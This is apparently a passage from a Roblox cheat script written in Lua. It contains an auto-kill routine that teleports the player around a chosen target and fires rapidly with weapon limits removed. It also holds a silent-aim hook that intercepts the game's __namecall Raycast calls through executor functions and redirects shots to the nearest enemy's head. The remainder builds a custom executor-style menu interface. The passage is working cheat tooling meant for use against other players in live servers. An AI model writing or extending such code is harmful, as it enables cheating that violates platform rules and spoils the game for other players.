            state.fireElapsed = 0
        else
            ok, err = firePlayerListKillStyle(tool, target)
            if ok then
                sent = 1
                state.fireElapsed = 0
            else
                lastError = err
            end
        end
    end

    local fireInterval = tonumber(CONFIG.SHOT_INTERVAL) or 0.020
    if type(laserValues) == "table" and tonumber(laserValues.FireRate) then
        fireInterval = tonumber(laserValues.FireRate)
    end
    fireInterval = math.clamp(fireInterval, 0.010, 0.050)
    if sent == 0 then
        local due = math.floor(state.fireElapsed / fireInterval)
        due = math.clamp(due, 0, tonumber(CONFIG.MAX_CATCHUP_SHOTS) or 4)
        if due > 0 then
            state.fireElapsed = math.max(0, state.fireElapsed - fireInterval * due)
            for _ = 1, due do
                if not tool.Parent or not target.Parent then break end
                local ok, err = firePlayerListKillStyle(tool, target)
                if ok then
                    sent += 1
                else
                    lastError = err
                    break
                end
            end
        end
    end

    if sent > 0 then return true, nil, sent end
    if forceShot and lastError then return false, lastError, 0 end
    return true, lastError, 0
end

local function stop(silent)
    state.active = false
    state.stopSerial += 1
    if state.connection then
        state.connection:Disconnect()
        state.connection = nil
    end
    if state.gunNoLimitOwned and type(laserCommand) == "function" then
        pcall(laserCommand, "off", true)
    end
    state.gunNoLimitOwned = false
    state.gunNoLimitWasEnabled = false
    restoreGunNoLimit()
    local character, root = getCharacterParts(localPlayer)
    if root and state.origin and character == state.originCharacter then
        pcall(function()
            root.CFrame = state.origin
            root.AssemblyLinearVelocity = Vector3.zero
            root.AssemblyAngularVelocity = Vector3.zero
        end)
    end
    state.target = nil
    state.origin = nil
    state.originCharacter = nil
    state.respawnLoadoutBusy = false
    state.reloadAllBusy = false
    state.targetWasAlive = false
    state.fireElapsed = 0
    setStatus("Stopped")
    if not silent then notify("DISABLED: position restored") end
end

local function start(target)
    if not target or target.Parent ~= Players then
        notify("Select a valid target player")
        return
    end
    local myCharacter, myRoot, myHumanoid = getCharacterParts(localPlayer)
    if not myRoot or not myHumanoid or myHumanoid.Health <= 0 then
        notify("Your character is not ready")
        return
    end

    if sameTeam(target) then
        setStatus("ERROR TARGET")
        notify("ERROR TARGET: Target is on the same team as you.", 6)
        return
    end

    if state.active then stop(true) end
    state.gunNoLimitWasEnabled = (type(laserEnabled) == "boolean" and laserEnabled == true)
    state.gunNoLimitOwned = not state.gunNoLimitWasEnabled
    syncRealGunNoLimit()

    state.target = target
    state.origin = myRoot.CFrame
    state.originCharacter = myCharacter
    state.active = true
    state.startTime = os.clock()
    state.lastShot = 0
    state.lastTp = -math.huge
    state.lastForcefieldRoam = -math.huge
    state.tpIndex = 0
    state.teleports = 0
    state.lastPickup = -math.huge
    state.lastReload = -math.huge
    state.shots = 0
    state.localProtectionWait = false
    state.lastLoadoutEnsure = -math.huge
    state.loadoutEnsureBusy = false
    state.failedLoadout = nil
    state.fireElapsed = 0
    state.respawnLoadoutBusy = false
    state.consecutiveFireFails = 0
    state.reloadAllBusy = false
    do
        local initialCharacter = target.Character
        local initialHumanoid = initialCharacter and initialCharacter:FindFirstChildOfClass("Humanoid")
        state.targetWasAlive = initialHumanoid ~= nil and initialHumanoid.Health > 0
    end
    local serial = state.stopSerial
    setStatus("Active on @" .. target.Name)
    notify("ON @" .. target.Name .. " | MP5 + Remington")

    state.connection = RunService.Heartbeat:Connect(function(dt)
        if not state.active or serial ~= state.stopSerial then return end
        if not target.Parent then
            notify("TARGET LEFT: @" .. target.Name .. " left the server. AutoHvH stopped.", 6)
            stop(true)
            return
        end

        if sameTeam(target) then
            stop(true)
            setStatus("ERROR TARGET")
            notify("ERROR TARGET: Target is on the same team as you.", 6)
            return
        end

        local character, root, humanoid = getCharacterParts(localPlayer)
        if not character or not root or not humanoid or humanoid.Health <= 0 then
            state.fireElapsed = 0
            setStatus("WAITING FOR YOUR RESPAWN")
            return
        end

        if character ~= state.originCharacter then
            state.origin = root.CFrame
            state.originCharacter = character
            state.localProtectionWait = false
            state.fireElapsed = 0
            state.lastLoadoutEnsure = -math.huge
            state.loadoutEnsureBusy = false
            state.failedLoadout = nil
            return
        end

        ensureLoadout()
        if state.loadoutEnsureBusy then
            state.fireElapsed = 0
            setStatus("RECOVERING LOADOUT")
            return
        end

        if not state.localProtectionWait and shouldWaitForLocalProtection(character, root) then
            state.localProtectionWait = true
        end
        if state.localProtectionWait then
            if hasLocalForceField(character) then
                syncRealGunNoLimit()
                state.fireElapsed = 0
                setStatus("WAITING: YOUR FORCEFIELD")
                return
            end
            state.localProtectionWait = false
            state.lastTp = -math.huge
        end

        local targetCharacter, targetRoot, targetHumanoid, head = getCharacterParts(target)
        local targetAliveNow = targetCharacter ~= nil
            and targetRoot ~= nil
            and targetHumanoid ~= nil
            and targetHumanoid.Health > 0
            and head ~= nil

        if state.targetWasAlive and not targetAliveNow then
            state.targetWasAlive = false
            reloadAllWeaponsAfterTargetDeath()
        elseif targetAliveNow then
            state.targetWasAlive = true
        end

        local blockReason = getTargetBlockReason(target, targetCharacter, targetRoot, targetHumanoid, head)

        if blockReason then
            syncRealGunNoLimit()
            state.fireElapsed = 0
            if state.reloadAllBusy then
                setStatus("TARGET DOWN: RELOADING ALL WEAPONS")
            else
                setStatus(blockReason)
            end
            return
        end

        if state.reloadAllBusy then
            syncRealGunNoLimit()
            state.fireElapsed = 0
            setStatus("TARGET RESPAWNED: FINISHING ALL-WEAPON RELOAD")
            return
        end

        syncRealGunNoLimit()

        local tool = getPlayerListKillTool() or findGun()
        if not tool then
            setStatus("WAITING FOR WEAPON")
            return
        end
        applyGunNoLimit(tool)
        if tool.Parent ~= character then
            pcall(function() humanoid:EquipTool(tool) end)
            applyGunNoLimit(tool)
            if tool.Parent ~= character then
                setStatus("Equipping " .. tool.Name .. " + GunNoLimit")
                return
            end
        end
        if reloadIfNeeded(tool) then return end

        local teleported = teleportAroundTarget(root, targetRoot, head)
        if teleported then
            root.AssemblyLinearVelocity = Vector3.zero
            root.AssemblyAngularVelocity = Vector3.zero
        end

        local ok, err, sent = fireTrackingDue(tool, target, root, dt, teleported)

        if sent > 0 then
            state.lastShot = os.clock()
            state.shots += sent
            setStatus("GUNNOLIMIT KILL FIRE x" .. tostring(sent)
                .. " | TP " .. tostring(((state.tpIndex - 1) % CONFIG.TP_POINTS) + 1)
                .. "/" .. tostring(CONFIG.TP_POINTS) .. " | -> @" .. target.Name)
        elseif teleported then
            setStatus("GUNNOLIMIT LOCK @" .. target.Name .. " | shot queued")
        end
    end)
end
local SilentAimEnabled = false
local FOV = 200
local FOVTog = true
local plrs, UIS, camera = game:GetService'Players', game:GetService'UserInputService', workspace.CurrentCamera
local localPlayer = plrs.LocalPlayer
local CheckHostile = function(v)
    if localPlayer.Team.Name == 'Guards' then
        if v.Team.Name == 'Inmates' then
            local Killable, TazeAllowed = v.Character:GetAttribute'Hostile' or v.Character:GetAttribute'EnteredArmory' or v.Character:GetAttribute'PunchedSomeone', v.Character:GetAttribute'Trespassing'

            return Killable or TazeAllowed
        elseif v.Team.Name == 'Criminals' then
            return true
        end
    end
    if v.Team.Name ~= localPlayer.Team.Name then
        return true
    end

    return false
end
local function closestopp(origin)
    local closestDistance, closestPlayer = math.huge
    if FOVTog and FOV then
        closestDistance = FOV
    end

    local rayOrigin = origin or camera.CFrame.Position
    for _, v in plrs:GetPlayers() do
        if v ~= localPlayer and v.Character and v.Character:FindFirstChild('HumanoidRootPart') and v.Character:FindFirstChild('Humanoid') then
            if v.Character.Humanoid.Health == 0 then
                continue
            end
            local Hostile = CheckHostile(v)
            if not Hostile then
                continue
            end
            local characterPos = v.Character.HumanoidRootPart.Position
            local screenPos, onScreen = camera:WorldToScreenPoint(characterPos)
            if not onScreen then
                continue
            end
            local mousePos = UIS:GetMouseLocation()
            local distance = (Vector2.new(screenPos.X, screenPos.Y) - mousePos).Magnitude
            if distance < closestDistance then
                local rayDirection = (characterPos - rayOrigin)
                local raycastParams = RaycastParams.new()
                raycastParams.FilterType = Enum.RaycastFilterType.Exclude
                raycastParams.FilterDescendantsInstances = {localPlayer.Character, v.Character}
                raycastParams.IgnoreWater = true
                local rayResult = workspace.Raycast(workspace, rayOrigin, rayDirection, raycastParams)
                if rayResult then
                    continue
                end
                closestDistance = distance
                closestPlayer = v
            end
        end
    end
    return closestPlayer
end
local silent
silent = hookmetamethod(game, '__namecall', newcclosure(function(...)
    local method = getnamecallmethod()
    local args = {...}
    if SilentAimEnabled and not checkcaller() and method == 'Raycast' and args[1] == workspace then
        if typeof(args[2]) == 'Vector3'
            and typeof(args[3]) == 'Vector3'
            and typeof(args[4]) == 'RaycastParams' then
            local origin = args[2]
            local plr = closestopp(origin)
            if plr and plr.Character then
                local head = plr.Character:FindFirstChild('Head')
                if head then
                    args[3] = (head.Position - origin).Unit * 1000
                    setnamecallmethod(method)
                    return silent(table.unpack(args))
                end
            end
        end
    end
    setnamecallmethod(method)
    return silent(...)
end))
local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local RunService = game:GetService("RunService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local Teams = game:GetService("Teams")
local Debris = game:GetService("Debris")

local player = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")
local Camera = workspace.CurrentCamera

local old = playerGui:FindFirstChild("ScriptEditorUI")
if old then old:Destroy() end

local viewed_player = nil

task.spawn(function()
    while task.wait() do
        if viewed_player then
            if viewed_player.Character then
                local target_hum = viewed_player.Character:FindFirstChildOfClass("Humanoid")
                if target_hum and target_hum.Health > 0 then
                    if Camera.CameraSubject ~= target_hum then
                        Camera.CameraSubject = target_hum
                    end
                else
                    local self_hum = player.Character and player.Character:FindFirstChildOfClass("Humanoid")
                    if self_hum and Camera.CameraSubject ~= self_hum then
                        Camera.CameraSubject = self_hum
                    end
                end
            end
        end
    end
end)

--[[task.spawn(function()
    if game.GameId == 73885730 then
        local cars = workspace:WaitForChild("CarContainer", 10)
        if not cars then return end
        local to_revert = {}
        local function handle_descendant(descendant)
            if descendant:IsA("BasePart") and not to_revert[descendant] then 
                local is_seat = descendant:IsA("Seat") or descendant:IsA("VehicleSeat")
                if (descendant.CanCollide or is_seat) then
                    to_revert[descendant] = true
                    descendant.CanCollide = false
                    if is_seat then
                        descendant.Disabled = true
                    end
                end
            end
        end
        for _, car in cars:GetDescendants() do
            handle_descendant(car)
        end
        cars.DescendantAdded:Connect(handle_descendant)
        cars.DescendantRemoving:Connect(function(descendant)
            to_revert[descendant] = nil
        end)
    end
end)]]

local THEME = {
    label = "Synapse",
    barbedWire = true,
    palette = {
        window = Color3.fromRGB(32, 32, 34),
        top = Color3.fromRGB(50, 50, 54),
        tab = Color3.fromRGB(60, 60, 65),
        editor = Color3.fromRGB(22, 22, 24),
        outline = Color3.fromRGB(150, 150, 155),
        text = Color3.fromRGB(245, 245, 245),
        muted = Color3.fromRGB(170, 170, 175),
        accent = Color3.fromRGB(255, 255, 255),
        button = Color3.fromRGB(60, 60, 65),
        scrollThumb = Color3.fromRGB(150, 150, 155),
        fadeDark = Color3.fromRGB(28, 28, 30),
        fadeLight = Color3.fromRGB(70, 70, 75),
        caret = Color3.fromRGB(255, 255, 255),
        select = Color3.fromRGB(100, 100, 105),
    },
    assets = {
        von = "rbxassetid://236309969",
        menuDecal = "rbxassetid://236309969",
        windowDecal = "rbxassetid://236309969",
        sound = "rbxassetid://135244211779631",
    },
    decal = {
        anchor = Vector2.new(0.5, 0.5),
        position = UDim2.new(0.5, 0, 0.5, 0),
        size = UDim2.new(0.8, 0, 0.8, 0),
        scaleType = Enum.ScaleType.Fit,
    },
}

local C = THEME.palette

local function make(className, props, parent)
	local obj = Instance.new(className)
	for key, value in pairs(props) do
		obj[key] = value
	end
	obj.Parent = parent
	return obj
end

local function squareCorners(obj)
	return make("UICorner", { CornerRadius = UDim.new(0, 0) }, obj)
end

local function outline(obj)
	return make("UIStroke", {
		Color = C.outline,
		Thickness = 1,
		ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
	}, obj)
end

local function applyVerticalFade(obj)
	local gradient = make("UIGradient", { Rotation = 90 }, obj)
	gradient.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0.0, C.fadeDark),
		ColorSequenceKeypoint.new(0.5, C.fadeLight),
		ColorSequenceKeypoint.new(1.0, C.fadeDark),
	})
	return gradient
end

local gui = make("ScreenGui", {
	Name = "ScriptEditorUI",
	ResetOnSpawn = false,
	IgnoreGuiInset = true,
	DisplayOrder = 20,
	Enabled = true,
	ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
}, playerGui)

local WINDOW_W = 600
local WINDOW_H = 340
local TOP_HEIGHT = 22

local VON_SIZE = 100
local VON_MARGIN = 12

local SPIN_SPEED = 0.5
local SPIN_TILT = 0

local WIRE_IMAGE = "rbxassetid://131276017327535"
local WIRE_TRANSPARENCY = 0.5

local window = make("Frame", {
	Name = "MainWindow",
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.new(0.5, 0, 0.5, 0),
	Size = UDim2.fromOffset(WINDOW_W, WINDOW_H),
	BackgroundColor3 = C.window,
	BackgroundTransparency = 0.35,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	Visible = false,
}, gui)
squareCorners(window)
local windowStroke = outline(window)

local openSound = make("Sound", {
	Name = "OpenSound",
	SoundId = THEME.assets.sound,
	Volume = 1,
	Looped = false,
}, game:GetService("SoundService"))

local vonVideo = make("ImageLabel", {
	Name = "VonVideo",
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.new(0, VON_MARGIN + VON_SIZE / 2, 1, -VON_MARGIN - VON_SIZE / 2),
	Size = UDim2.fromOffset(VON_SIZE, VON_SIZE),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Image = THEME.assets.von,
	ScaleType = Enum.ScaleType.Fit,
	ZIndex = 49,
}, gui)
squareCorners(vonVideo)

task.spawn(function()
	local last = os.clock()
	local spinPhase = 0
	while vonVideo.Parent do
		local now = os.clock()
		local dt = now - last
		last = now
		spinPhase += dt * SPIN_SPEED * math.pi * 2

		vonVideo.Visible = true
		vonVideo.ScaleType = Enum.ScaleType.Stretch
		vonVideo.Rotation = SPIN_TILT
		local w = math.abs(math.cos(spinPhase))
		vonVideo.Size = UDim2.fromOffset(math.max(2, VON_SIZE * w), VON_SIZE)
		
		task.wait()
	end
end)

local von = make("ImageButton", {
	Name = "Von",
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.new(0, VON_MARGIN + VON_SIZE / 2, 1, -VON_MARGIN - VON_SIZE / 2),
	Size = UDim2.fromOffset(VON_SIZE, VON_SIZE),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	AutoButtonColor = false,
	Image = "",
	ImageTransparency = 1,
	ZIndex = 50,
}, gui)

local vonDragging = false
local vonDragged = false
local vonDragInput = nil
local vonDragStart = nil
local vonStartPos = nil

von.InputBegan:Connect(function(input)
	if input.UserInputType == Enum.UserInputType.MouseButton1
		or input.UserInputType == Enum.UserInputType.Touch then
		vonDragging = true
		vonDragged = false
		vonDragInput = input
		vonDragStart = input.Position
		vonStartPos = von.Position
		input.Changed:Connect(function()
			if input.UserInputState == Enum.UserInputState.End then
				if vonDragInput == input then
					vonDragging = false
					vonDragInput = nil
				end
			end
		end)
	end
end)

UserInputService.InputEnded:Connect(function(input)
	if input == vonDragInput then
		vonDragging = false
		vonDragInput = nil
	end
end)

UserInputService.InputChanged:Connect(function(input)
	if not vonDragging or not vonDragStart or not vonStartPos then return end
	local isDragMove = (input == vonDragInput and input.UserInputType == Enum.UserInputType.Touch)
		or (input.UserInputType == Enum.UserInputType.MouseMovement and vonDragInput and vonDragInput.UserInputType == Enum.UserInputType.MouseButton1)
	if isDragMove then
		local delta = input.Position - vonDragStart
		if delta.Magnitude > 6 then
			vonDragged = true
		end
		if vonDragged then
			local newPos = UDim2.new(
				vonStartPos.X.Scale, vonStartPos.X.Offset + delta.X,
				vonStartPos.Y.Scale, vonStartPos.Y.Offset + delta.Y
			)
			von.Position = newPos
			vonVideo.Position = newPos
		end
	end
end)

von.Activated:Connect(function()
	if vonDragged then
		vonDragged = false
		return
	end
	local wasOpen = window.Visible
	window.Visible = not window.Visible
	if not wasOpen then
		openSound:Play()
	end
end)

von.Visible = true
vonVideo.Visible = true

local initialDecal = THEME.decal
local windowDecal = make("ImageLabel", {
	Name = "WindowDecal",
	AnchorPoint = initialDecal.anchor,
	Position = initialDecal.position,
	Size = initialDecal.size,
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Image = THEME.assets.windowDecal,
	ImageColor3 = Color3.fromRGB(255, 255, 255),
	ImageTransparency = 0.3,
	ScaleType = initialDecal.scaleType,
	ZIndex = 1,
}, window)

local topbar = make("Frame", {
	Name = "Topbar",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.new(1, 0, 0, TOP_HEIGHT),
	BackgroundColor3 = Color3.fromRGB(255, 255, 255),
	BorderSizePixel = 0,
	Active = true,
	ZIndex = 3,
}, window)
local topbarGradient = applyVerticalFade(topbar)

local topWire = make("ImageLabel", {
	Name = "BarbedWire",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Image = WIRE_IMAGE,
	ImageTransparency = WIRE_TRANSPARENCY,
	ScaleType = Enum.ScaleType.Stretch,
	Visible = true,
	ZIndex = 4,
}, topbar)

local menu = make("Frame", {
	Name = "Menu",
	Position = UDim2.fromOffset(6, 0),
	Size = UDim2.new(1, -12, 1, 0),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ZIndex = 5,
}, topbar)

local menuDecal = make("ImageLabel", {
	Name = "MenuDecal",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.fromOffset(TOP_HEIGHT, TOP_HEIGHT),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Image = THEME.assets.menuDecal,
	ScaleType = Enum.ScaleType.Fit,
	ZIndex = 7,
}, menu)

local function menuButton(parent, name, x, width, text)
	return make("TextButton", {
		Name = name,
		Position = UDim2.fromOffset(x, 0),
		Size = UDim2.fromOffset(width, TOP_HEIGHT),
		BackgroundTransparency = 1,
		BorderSizePixel = 0,
		Text = text,
		Font = Enum.Font.Ubuntu,
		TextSize = 10,
		TextColor3 = C.text,
		AutoButtonColor = true,
		ZIndex = 7,
	}, parent)
end

local mainButton = menuButton(menu, "Main", 26, 37, "main")
local visualsButton = menuButton(menu, "Visuals", 65, 52, "visuals")

local miscButton = menuButton(menu, "Misc", 119, 40, "misc")
local plButton = menuButton(menu, "PL", 161, 30, "pl")
local keybinds = {button = menuButton(menu, "Keybinds", 193, 58, "keybinds")}

local selectionOverlay = make("Frame", {
	Name = "SelectionOverlay",
	BackgroundColor3 = C.select,
	BackgroundTransparency = 0.55,
	BorderSizePixel = 0,
	Visible = false,
	ZIndex = 8,
}, menu)
local selectionStroke = make("UIStroke", {
	Color = C.select,
	Thickness = 1,
	Transparency = 0,
	ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
}, selectionOverlay)

local selActive = false
local selMoved = false
local selStartX, selStartY = 0, 0
local DRAG_THRESHOLD = 6

local function menuContains(x, y)
	local abs = menu.AbsolutePosition
	local sz = menu.AbsoluteSize
	return x >= abs.X and x <= abs.X + sz.X and y >= abs.Y and y <= abs.Y + sz.Y
end

local function toMenuLocal(x, y)
	local abs = menu.AbsolutePosition
	return x - abs.X, y - abs.Y
end

UserInputService.InputBegan:Connect(function(input, processed)
	if processed then return end
	if input.UserInputType ~= Enum.UserInputType.MouseButton1
		and input.UserInputType ~= Enum.UserInputType.Touch then return end
	if not window.Visible then return end
	if not menuContains(input.Position.X, input.Position.Y) then return end
	selActive = true
	selMoved = false
	selStartX, selStartY = toMenuLocal(input.Position.X, input.Position.Y)
	selectionOverlay.Position = UDim2.fromOffset(selStartX, selStartY)
	selectionOverlay.Size = UDim2.fromOffset(1, 1)
	selectionOverlay.Visible = false
end)

UserInputService.InputChanged:Connect(function(input)
	if not selActive then return end
	if input.UserInputType ~= Enum.UserInputType.MouseMovement
		and input.UserInputType ~= Enum.UserInputType.Touch then return end
	local cx, cy = toMenuLocal(input.Position.X, input.Position.Y)
	local dx = cx - selStartX
	local dy = cy - selStartY
	if not selMoved and (dx * dx + dy * dy) >= DRAG_THRESHOLD * DRAG_THRESHOLD then
		selMoved = true
		selectionOverlay.Visible = true
	end
	if selMoved then
		local x1 = math.min(selStartX, cx)
		local y1 = math.min(selStartY, cy)
		local x2 = math.max(selStartX, cx)
		local y2 = math.max(selStartY, cy)
		selectionOverlay.Position = UDim2.fromOffset(x1, y1)
		selectionOverlay.Size = UDim2.fromOffset(math.max(1, x2 - x1), math.max(1, y2 - y1))
	end
end)

UserInputService.InputEnded:Connect(function(input)
	if input.UserInputType ~= Enum.UserInputType.MouseButton1
		and input.UserInputType ~= Enum.UserInputType.Touch then return end
	if selActive then
		selActive = false
		selectionOverlay.Visible = false
	end
end)

local function wasDrag()
	return selMoved
end

local content = make("Frame", {
	Name = "Content",
	Position = UDim2.fromOffset(0, TOP_HEIGHT),
	Size = UDim2.new(1, 0, 1, -TOP_HEIGHT),
	BackgroundColor3 = C.window,
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	ClipsDescendants = true,
}, window)

local leftHalf = make("Frame", {
	Name = "LeftHalf",
	Position = UDim2.fromOffset(6, 6),
	Size = UDim2.new(0.5, -9, 1, -12),
	BackgroundColor3 = C.editor,
	BackgroundTransparency = 0.2,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	ZIndex = 2,
}, content)
squareCorners(leftHalf)
outline(leftHalf)

local rightHalf = make("Frame", {
	Name = "RightHalf",
	Position = UDim2.new(0.5, 3, 0, 6),
	Size = UDim2.new(0.5, -9, 1, -12),
	BackgroundColor3 = C.editor,
	BackgroundTransparency = 0.2,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	ZIndex = 2,
}, content)
squareCorners(rightHalf)
outline(rightHalf)

local function makeRowToggle(parent, text, order, callback, default_state)
	local row = make("TextButton", {
		Size = UDim2.new(1, 0, 0, 26),
		BackgroundColor3 = C.tab,
		BackgroundTransparency = 0.5,
		BorderSizePixel = 0,
		Text = "",
		AutoButtonColor = false,
		LayoutOrder = order,
		ZIndex = 12,
	}, parent)
	squareCorners(row)
	outline(row)
	
	local dot = make("Frame", {
		Position = UDim2.fromOffset(8, 9),
		Size = UDim2.fromOffset(8, 8),
		BackgroundColor3 = C.muted,
		BorderSizePixel = 0,
		ZIndex = 13,
	}, row)
	squareCorners(dot)
	
	local label = make("TextLabel", {
		Position = UDim2.fromOffset(22, 0),
		Size = UDim2.new(1, -22, 1, 0),
		BackgroundTransparency = 1,
		Text = text,
		Font = Enum.Font.Ubuntu,
		TextSize = 11,
		TextColor3 = C.muted,
		TextXAlignment = Enum.TextXAlignment.Left,
		ZIndex = 13,
	}, row)
	
	local state = { value = default_state or false, row = row }
	
	local function update_visual()
		dot.BackgroundColor3 = state.value and C.accent or C.muted
		label.TextColor3 = state.value and C.accent or C.muted
		TweenService:Create(row, TweenInfo.new(0.1), { BackgroundTransparency = state.value and 0.2 or 0.5 }):Play()
		local s = row:FindFirstChildOfClass("UIStroke")
		if s then 
			s.Color = state.value and C.accent or C.outline
			s.Transparency = state.value and 0 or 0.4 
		end
	end
	
	function state:set(val, skip_callback)
		self.value = val
		update_visual()
		if not skip_callback and callback then
			callback(val)
		end
	end
	
	row.MouseEnter:Connect(function()
		TweenService:Create(row, TweenInfo.new(0.1), { BackgroundTransparency = 0.3 }):Play()
	end)
	row.MouseLeave:Connect(function()
		if not state.value then
			TweenService:Create(row, TweenInfo.new(0.1), { BackgroundTransparency = 0.5 }):Play()
		end
	end)
	
	row.Activated:Connect(function()
		state:set(not state.value)
	end)
	
	update_visual()
	
	return state
end
local function makeRowButton(parent, text, order, callback)
    local row = make("TextButton", {
        Size = UDim2.new(1, 0, 0, 26),
        BackgroundColor3 = C.tab,
        BackgroundTransparency = 0.5,
        BorderSizePixel = 0,
        Text = "",
        AutoButtonColor = false,
        LayoutOrder = order,
        ZIndex = 12,
    }, parent)
    squareCorners(row)
    outline(row)
    local dot = make("Frame", {
        Position = UDim2.fromOffset(8, 9),
        Size = UDim2.fromOffset(8, 8),
        BackgroundColor3 = C.muted,
        BorderSizePixel = 0,
        ZIndex = 13,
    }, row)
    squareCorners(dot)
    local label = make("TextLabel", {
        Position = UDim2.fromOffset(22, 0),
        Size = UDim2.new(1, -22, 1, 0),
        BackgroundTransparency = 1,
        Text = text,
        Font = Enum.Font.Ubuntu,
        TextSize = 11,
        TextColor3 = C.muted,
        TextXAlignment = Enum.TextXAlignment.Left,
        ZIndex = 13,
    }, row)
    local arrow = make("TextLabel", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, -8, 0.5, 0),
        Size = UDim2.fromOffset(14, 16),
        BackgroundTransparency = 1,
        Text = ">",
        Font = Enum.Font.Ubuntu,
        TextSize = 11,
        TextColor3 = C.muted,
        TextXAlignment = Enum.TextXAlignment.Right,
        ZIndex = 13,
    }, row)
    row.MouseEnter:Connect(function()
        TweenService:Create(row, TweenInfo.new(0.1), { BackgroundTransparency = 0.3 }):Play()
        label.TextColor3 = C.accent
        arrow.TextColor3 = C.accent
        dot.BackgroundColor3 = C.accent
    end)
    row.MouseLeave:Connect(function()
        TweenService:Create(row, TweenInfo.new(0.1), { BackgroundTransparency = 0.5 }):Play()
        label.TextColor3 = C.muted
        arrow.TextColor3 = C.muted
        dot.BackgroundColor3 = C.muted
    end)
    row.Activated:Connect(function()
        TweenService:Create(row, TweenInfo.new(0.05), { BackgroundTransparency = 0.2 }):Play()
        task.delay(0.08, function()
            if row.Parent then
                TweenService:Create(row, TweenInfo.new(0.1), { BackgroundTransparency = 0.5 }):Play()
            end
        end)
        if callback then
            callback()
        end
    end)

    return row
end
local function makeRowSlider(parent, text, order, min_val, max_val, default_val, callback)
    local row = make("Frame", {
        Size = UDim2.new(1, 0, 0, 26),
        BackgroundColor3 = C.tab,
        BackgroundTransparency = 0.5,
        BorderSizePixel = 0,
        LayoutOrder = order,
        ZIndex = 12,
    }, parent)
    squareCorners(row)
    outline(row)

    local label = make("TextLabel", {
        Position = UDim2.fromOffset(8, 0),
        Size = UDim2.new(0.45, -8, 1, 0),
        BackgroundTransparency = 1,
        Text = text,
        Font = Enum.Font.Ubuntu,
        TextSize = 11,
        TextColor3 = C.muted,
        TextXAlignment = Enum.TextXAlignment.Left,
        ZIndex = 13,
    }, row)

    local valueLbl = make("TextLabel", {
        AnchorPoint = Vector2.new(1, 0.5),
        Position = UDim2.new(1, -8, 0.5, 0),
        Size = UDim2.fromOffset(44, 16),
        BackgroundTransparency = 1,
        Text = tostring(default_val),
        Font = Enum.Font.Code,
        TextSize = 11,
        TextColor3 = C.accent,
        TextXAlignment = Enum.TextXAlignment.Right,
        ZIndex = 13,
    }, row)

    local track = make("Frame", {
        AnchorPoint = Vector2.new(0, 0.5),
        Position = UDim2.new(0, 120, 0.5, 0),
        Size = UDim2.new(1, -176, 0, 4),
        BackgroundColor3 = C.editor,
        BackgroundTransparency = 0.2,
        BorderSizePixel = 0,
        ZIndex = 13,
    }, row)
    squareCorners(track)

    local fill = make("Frame", {
        Size = UDim2.new(0, 0, 1, 0),
        BackgroundColor3 = C.accent,
        BackgroundTransparency = 0.2,
        BorderSizePixel = 0,
        ZIndex = 14,
    }, track)
    squareCorners(fill)

    local knob = make("Frame", {
        AnchorPoint = Vector2.new(0.5, 0.5),
        Position = UDim2.new(0, 0, 0.5, 0),
        Size = UDim2.fromOffset(8, 14),
        BackgroundColor3 = C.accent,
        BorderSizePixel = 0,
        ZIndex = 15,
    }, track)
    squareCorners(knob)

    local state = { value = default_val, row = row }
    local dragging = false

    local function clamp(v)
        return math.clamp(v, min_val, max_val)
    end

    local function apply_visual(val)
        local alpha = (max_val > min_val) and ((val - min_val) / (max_val - min_val)) or 0
        alpha = math.clamp(alpha, 0, 1)
        fill.Size = UDim2.new(alpha, 0, 1, 0)
        knob.Position = UDim2.new(alpha, 0, 0.5, 0)
        valueLbl.Text = (math.floor(val * 100 + 0.5) / 100) == math.floor(val)
            and tostring(math.floor(val))
            or string.format("%.2f", val)
    end

    function state:set(val, skip_callback)
        self.value = clamp(val)
        apply_visual(self.value)
        if not skip_callback and callback then
            callback(self.value)
        end
    end

    local function from_x(abs_x)
        local abs = track.AbsolutePosition
        local sz = track.AbsoluteSize
        local alpha = (abs_x - abs.X) / math.max(1, sz.X)
        return min_val + (max_val - min_val) * math.clamp(alpha, 0, 1)
    end

    track.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch then
            dragging = true
            state:set(from_x(input.Position.X))
        end
    end)

    UserInputService.InputChanged:Connect(function(input)
        if not dragging then return end
        if input.UserInputType == Enum.UserInputType.MouseMovement
            or input.UserInputType == Enum.UserInputType.Touch then
            state:set(from_x(input.Position.X))
        end
    end)

    UserInputService.InputEnded:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1
            or input.UserInputType == Enum.UserInputType.Touch then
            dragging = false
        end
    end)

    apply_visual(state.value)
    return state
end

local visualsView = make("Frame", {
	Name = "VisualsView",
	Position = UDim2.fromOffset(0, 0),
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundColor3 = C.window,
	BackgroundTransparency = 0.1,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	Visible = false,
	ZIndex = 10,
}, content)
squareCorners(visualsView)

local visualsTitle = make("TextLabel", {
	Name = "VisualsTitle",
	Position = UDim2.fromOffset(12, 8),
	Size = UDim2.new(1, -24, 0, 20),
	BackgroundTransparency = 1,
